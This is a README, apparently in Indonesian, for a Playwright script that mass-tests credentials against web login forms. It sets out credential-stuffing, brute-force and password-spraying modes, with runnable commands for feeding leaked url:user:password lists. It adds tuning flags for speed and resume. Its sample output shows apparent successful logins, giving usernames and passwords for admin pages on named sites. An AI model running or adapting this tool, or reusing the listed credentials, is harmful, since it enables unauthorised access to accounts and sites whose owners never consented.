# cekin_v3.py — Login Checker (Playwright)

Cek login form secara massal menggunakan Playwright. Navigate sekali, loop fill/submit tanpa reload (console-mode style).

## Install

```bash
pip install playwright fake-useragent tqdm colorama
playwright install chromium
```

## Mode Attack

### 1. ULP (url:login:password)
File isinya `url:username:password` per baris (format g8.txt). Tiap line punya URL sendiri.

```bash
python cekin_v3.py -m ulp -ulp g8.txt
```

### 2. Combolist (file `user:pass`)
Pakai file yang isinya `username:password` per baris.

```bash
python cekin_v3.py -link nukeallsubdo.txt -m combolist -up username-password.txt
```

### 3. Combolist (semua kombinasi `-u` + `-p`)
Generate semua kombinasi username × password.

```bash
python cekin_v3.py -link nukeallsubdo.txt -m combolist -u username.txt -p password.txt
```

### 4. Sniper (semua kombinasi)
Sama seperti combolist kombinasi, tapi mode terpisah.

```bash
python cekin_v3.py -link nukeallsubdo.txt -m sniper -u username.txt -p password.txt
```

### 5. Single User (1 user vs banyak password)
Brute force 1 username dengan semua password dari file.

```bash
python cekin_v3.py -link nukeallsubdo.txt -m single-user --username admin -p password.txt
```

### 6. Single Password (banyak user vs 1 password)
Spray attack: coba 1 password ke semua username.

```bash
python cekin_v3.py -link nukeallsubdo.txt -m single-pass -u username.txt --password admin123
```

## Opsi Tambahan

| Flag | Default | Keterangan |
|------|---------|------------|
| `-t 20` | 10 | Jumlah URL concurrent |
| `-c 200` | 100 | Credential per chunk |
| `--ctx 30` | 20 | Max browser context per URL |
| `--headed` | off | Tampilkan browser |
| `--scan-only` | off | Hanya scan URL, tidak attack |
| `--skip-scan` | off | Skip scan, langsung attack |
| `-o result.txt` | auto | Nama file output |
| `--resume` | off | Lanjutkan dari Ctrl+C terakhir |

## Resume (Lanjut Setelah Stop)

```bash
# Jalankan pertama kali
python cekin_v3.py -m ulp -ulp g8.txt

# Ctrl+C untuk stop
# Lanjutkan:
python cekin_v3.py -m ulp -ulp g8.txt --resume
```

## Contoh Full Speed

```bash
python cekin_v3.py -m ulp -ulp g8.txt -t 20 --ctx 30 -c 200
python cekin_v3.py -link nukeallsubdo.txt -m combolist -u username.txt -p password.txt -t 20 --ctx 30 -c 200
```

## Output

Satu file master, ditulis real-time:

```
# 2026-02-15 09:28:38 | ULP | 37 URLs | 384 creds
https://rajawali988.com/admin:admin:pass123
https://tanganemas.com/admin:master:yogi
STUCK:https://kaisarslot777.com/admin:testuser:test123:TIMEOUT
```

- **Hit**: `url:username:password`
- **Stuck**: `STUCK:url:username:password:ERROR_TYPE`

Monitor live: `tail -f master-*.txt`
